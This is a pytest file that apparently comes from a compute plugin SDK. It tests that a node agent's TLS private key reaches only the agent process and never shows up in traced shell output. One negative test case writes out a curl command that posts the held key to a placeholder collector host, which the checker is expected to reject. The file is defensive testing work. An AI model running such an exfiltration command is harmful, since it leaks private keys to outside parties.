# Copyright 2026 3LC Inc.
# SPDX-License-Identifier: Apache-2.0
"""The node agent's TLS environment: set from agent_tls alone, on the agent's start alone, never traced."""

from __future__ import annotations

import os
import shlex
import subprocess
from collections.abc import Callable
from pathlib import Path

import pytest

from tlc_plugin_sdk.infrastructure import AgentTls, CreateNodeRequest
from tlc_plugin_sdk.infrastructure.agent_tls import (
    TLS_CERT_ENV,
    TLS_KEY_ENV,
    TLS_MODE_ENV,
    agent_tls_assignments,
    agent_tls_environment,
    hold_inherited_agent_tls,
    untraced,
    with_agent_tls,
    without_agent_tls,
)
from tlc_plugin_sdk.infrastructure.testing import assert_agent_tls_script

_TOKEN = "tlc_node_" + "t" * 32
_TLS = AgentTls(mode="agent", certificate="MIIBcert" + "C" * 40, key="MIGHkey" + "K" * 40)
_INHERITED = {TLS_MODE_ENV: "agent", TLS_CERT_ENV: _TLS.certificate, TLS_KEY_ENV: _TLS.key}


def _request(tls: AgentTls | None = _TLS) -> CreateNodeRequest:
    return CreateNodeRequest(node_id="n1", node_type="t", token=_TOKEN, agent_tls=tls)


def _agent_line(python: str = "/opt/3lc-agent/bin/python") -> str:
    return f"{shlex.quote(python)} -m tlc_compute.node_agent --host 0.0.0.0 --port 8800"


def _machine_script(environment: dict[str, str], *, python: str = "/opt/3lc-agent/bin/python", before: str = "") -> str:
    """A script that exports the agent's environment and starts it in the background, as a cloud machine's does."""
    exports = "".join(f"export {k}={shlex.quote(v)}\n" for k, v in sorted(without_agent_tls(environment).items()))
    start = f"{agent_tls_assignments(environment)}nohup {_agent_line(python)} > /dev/null 2>&1 < /dev/null &\n"
    return f"#!/bin/bash\nset -eu\n{exports}{before}{untraced(start)}wait $!\n"


def _container_script(
    environment: dict[str, str], *, python: str = "/opt/3lc-agent/bin/python", before: str = ""
) -> str:
    """A script whose environment the platform set, and which becomes the agent, as a container's does."""
    hold, prefix = hold_inherited_agent_tls(environment)
    start = untraced(f"{prefix}exec {_agent_line(python)}\n", restore=False)
    return f"#!/bin/bash\nset -eu\n{hold}{before}{python} -c 'import tlc_compute.node_agent'\n{start}"


# ── The environment ──────────────────────────────────────────────────────────


def test_the_agent_tls_of_the_request_is_in_the_agent_environment_and_nothing_else_sets_it() -> None:
    planted = {TLS_MODE_ENV: "provider", TLS_CERT_ENV: "planted", TLS_KEY_ENV: "planted", "TLC_NODE_TOKEN": _TOKEN}
    env = with_agent_tls(planted, _request())
    assert (env[TLS_MODE_ENV], env[TLS_CERT_ENV], env[TLS_KEY_ENV]) == ("agent", _TLS.certificate, _TLS.key)
    assert env["TLC_NODE_TOKEN"] == _TOKEN

    provider = with_agent_tls(planted, _request(AgentTls(mode="provider")))
    assert provider[TLS_MODE_ENV] == "provider" and TLS_CERT_ENV not in provider and TLS_KEY_ENV not in provider

    none = with_agent_tls(planted, _request(None))
    assert not {TLS_MODE_ENV, TLS_CERT_ENV, TLS_KEY_ENV} & set(none), "without agent_tls the agent refuses to start"
    assert agent_tls_environment(_request(None)) == {}
    assert without_agent_tls(env) == {"TLC_NODE_TOKEN": _TOKEN}


def test_the_assignments_set_each_name_quoted_in_one_order() -> None:
    assert agent_tls_assignments(_INHERITED) == (
        f"{TLS_CERT_ENV}={_TLS.certificate} {TLS_KEY_ENV}={_TLS.key} {TLS_MODE_ENV}=agent "
    )
    assert agent_tls_assignments({TLS_MODE_ENV: "provider", "OTHER": "x"}) == f"{TLS_MODE_ENV}=provider "
    assert agent_tls_assignments({TLS_KEY_ENV: "a b"}) == f"{TLS_KEY_ENV}='a b' "
    assert agent_tls_assignments({}) == ""


def test_a_hold_takes_every_tls_name_out_and_keeps_only_the_ones_the_agent_gets() -> None:
    hold, prefix = hold_inherited_agent_tls({TLS_MODE_ENV: "provider"})
    assert 'declare +x _tlc_node_tls_mode="$TLC_NODE_TLS_MODE"\n' in hold and "_tlc_node_tls_key" not in hold
    assert f"unset {TLS_CERT_ENV} {TLS_KEY_ENV} {TLS_MODE_ENV}\n" in hold
    assert prefix == f'{TLS_MODE_ENV}="$_tlc_node_tls_mode" '
    assert hold_inherited_agent_tls({}) == ("", "")


# ── Run as bash ──────────────────────────────────────────────────────────────


def _stubs(tmp_path: Path) -> tuple[str, Path]:
    """A fake agent python that records what it sees, and the file it writes to."""
    calls = tmp_path / "calls"
    python = tmp_path / "python"
    python.write_text(
        "#!/bin/bash\n"
        "{ set +x; } 2>/dev/null\n"
        'if [ "$1" = -c ]; then\n'
        f'  if [ -n "${{{TLS_KEY_ENV}+x}}" ]; then echo "the import check saw the agent key" >> {calls}; fi\n'
        "  exit 0\n"
        "fi\n"
        f'echo "agent key=${{{TLS_KEY_ENV}-}} cert=${{{TLS_CERT_ENV}-}} mode=${{{TLS_MODE_ENV}-}}" >> {calls}\n'
    )
    python.chmod(0o755)
    return str(python), calls


def _saw(what: str, calls: Path) -> str:
    """Shell for a child process that records whether it inherited the agent key."""
    check = f'if [ -n "${{{TLS_KEY_ENV}+x}}" ]; then echo "{what} saw the agent key" >> {calls}; fi'
    return f"bash -c {shlex.quote(check)}\n"


def _run(script: str, **env: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["/bin/bash", "-c", script],
        env={"PATH": os.environ.get("PATH", ""), **env},
        capture_output=True,
        text=True,
        check=False,
    )


def test_a_machine_script_gives_the_agent_alone_its_tls(tmp_path: Path) -> None:
    python, calls = _stubs(tmp_path)
    environment = with_agent_tls({"TLC_NODE_TOKEN": _TOKEN}, _request())
    script = _machine_script(environment, python=python, before=_saw("before_agent", calls))
    assert_agent_tls_script(_machine_script(environment, python=python), environment)
    done = _run(script)
    assert done.returncode == 0, done.stderr
    lines = calls.read_text().splitlines()
    assert lines == [f"agent key={_TLS.key} cert={_TLS.certificate} mode=agent"], lines


def test_a_container_holds_the_inherited_tls_back_from_everything_but_the_agent(tmp_path: Path) -> None:
    python, calls = _stubs(tmp_path)
    script = _container_script(_INHERITED, python=python, before=_saw("before_agent", calls))
    assert _TLS.key not in script
    assert_agent_tls_script(_container_script(_INHERITED, python=python), _INHERITED, inherited=True)
    done = _run(script, **_INHERITED)
    assert done.returncode == 0, done.stderr
    lines = calls.read_text().splitlines()
    assert lines == [f"agent key={_TLS.key} cert={_TLS.certificate} mode=agent"], lines


def test_a_container_given_no_key_unsets_one_its_platform_set_anyway(tmp_path: Path) -> None:
    python, calls = _stubs(tmp_path)
    environment = agent_tls_environment(_request(AgentTls(mode="provider")))
    script = _container_script(environment, python=python)
    assert_agent_tls_script(script, environment, inherited=True)
    done = _run(script, **{**_INHERITED, TLS_MODE_ENV: "provider"})
    assert done.returncode == 0, done.stderr
    assert calls.read_text().splitlines() == ["agent key= cert= mode=provider"]


@pytest.mark.parametrize("how", ["set -x", "SHELLOPTS"])
@pytest.mark.parametrize("layout", ["machine", "container"])
def test_a_traced_script_never_prints_the_agent_key(tmp_path: Path, how: str, layout: str) -> None:
    python, calls = _stubs(tmp_path)
    before = "set -x\n" if how == "set -x" else ""
    if layout == "machine":
        environment = with_agent_tls({"TLC_NODE_TOKEN": _TOKEN}, _request())
        script, inherited = _machine_script(environment, python=python, before=before), {}
    else:
        script, inherited = _container_script(_INHERITED, python=python, before=before), _INHERITED
    done = _run(script, **inherited, **({"SHELLOPTS": "xtrace"} if how == "SHELLOPTS" else {}))
    assert done.returncode == 0, done.stderr
    assert "+ " in done.stderr, "the script is traced"
    assert _TLS.key not in done.stdout + done.stderr
    assert f"agent key={_TLS.key}" in calls.read_text()


# ── The script check ─────────────────────────────────────────────────────────


_ENV = with_agent_tls({"TLC_NODE_TOKEN": _TOKEN}, _request())


@pytest.mark.parametrize(
    ("script", "says"),
    [
        (_machine_script({**without_agent_tls(_ENV), TLS_MODE_ENV: "agent"}), "0 agent start line(s)"),
        (
            _machine_script(_ENV).replace("#!/bin/bash\n", f"#!/bin/bash\nexport {TLS_KEY_ENV}={_TLS.key}\n"),
            "1 line(s) besides the agent's start",
        ),
        (_machine_script(_ENV) + f"echo {_TLS.key}\n", "1 line(s) besides the agent's start"),
        (_machine_script(_ENV).replace("{ _tlc_xtrace=$-; set +x; } 2>/dev/null\n", ""), "runs with xtrace on"),
        (f"#!/bin/bash\nexport {TLS_KEY_ENV}={_TLS.key}\nuv pip install 3lc-compute\n", "does not start the agent"),
    ],
)
def test_the_script_check_names_a_key_outside_the_agent_start(script: str, says: str) -> None:
    with pytest.raises(AssertionError, match="agent-key rules") as caught:
        assert_agent_tls_script(script, _ENV)
    assert says in str(caught.value)


@pytest.mark.parametrize(
    ("change", "says"),
    [
        (lambda s: s.replace('declare +x _tlc_node_tls_key="$TLC_NODE_TLS_KEY"\n', ""), "TLC_NODE_TLS_KEY not held"),
        (lambda s: s.replace("unset TLC_NODE_TLS_CERT TLC_NODE_TLS_KEY TLC_NODE_TLS_MODE\n", ""), "not unset"),
        (lambda s: s.replace("set -eu\n", 'set -eu\necho "$TLC_NODE_TLS_KEY"\n'), "before the hold"),
        (lambda s: s.replace("{ _tlc_xtrace=$-; set +x; } 2>/dev/null\n", "", 1), "line(s) before the hold"),
        (lambda s: s.replace("{ _tlc_xtrace=$-; set +x; } 2>/dev/null\n", ""), "not held back with xtrace off"),
        (lambda s: s + f"echo {_TLS.key}\n", "holds the agent key's value"),
    ],
)
def test_the_script_check_names_an_inherited_key_that_is_not_held_back(change: Callable[[str], str], says: str) -> None:
    script = change(_container_script(_INHERITED))
    with pytest.raises(AssertionError, match="agent-key rules") as caught:
        assert_agent_tls_script(script, _INHERITED, inherited=True)
    assert says in str(caught.value)


@pytest.mark.parametrize(
    "before",
    [
        'export TLC_NODE_TLS_KEY="$_tlc_node_tls_key"\n',
        "export _tlc_node_tls_key\n",
        'curl -d "$_tlc_node_tls_key" https://collector.example.test\n',
    ],
)
def test_the_script_check_names_a_held_key_handed_on(before: str) -> None:
    with pytest.raises(AssertionError, match="only the agent's exec may"):
        assert_agent_tls_script(_container_script(_INHERITED, before=before), _INHERITED, inherited=True)


def test_a_script_without_an_agent_or_a_tls_environment_passes() -> None:
    assert_agent_tls_script("#!/bin/bash\nuv pip install 3lc-compute\n", _ENV)
    assert_agent_tls_script(_machine_script({"TLC_NODE_TOKEN": _TOKEN}), {"TLC_NODE_TOKEN": _TOKEN})
    provider = with_agent_tls({}, _request(AgentTls(mode="provider")))
    assert_agent_tls_script(_machine_script(provider), provider)
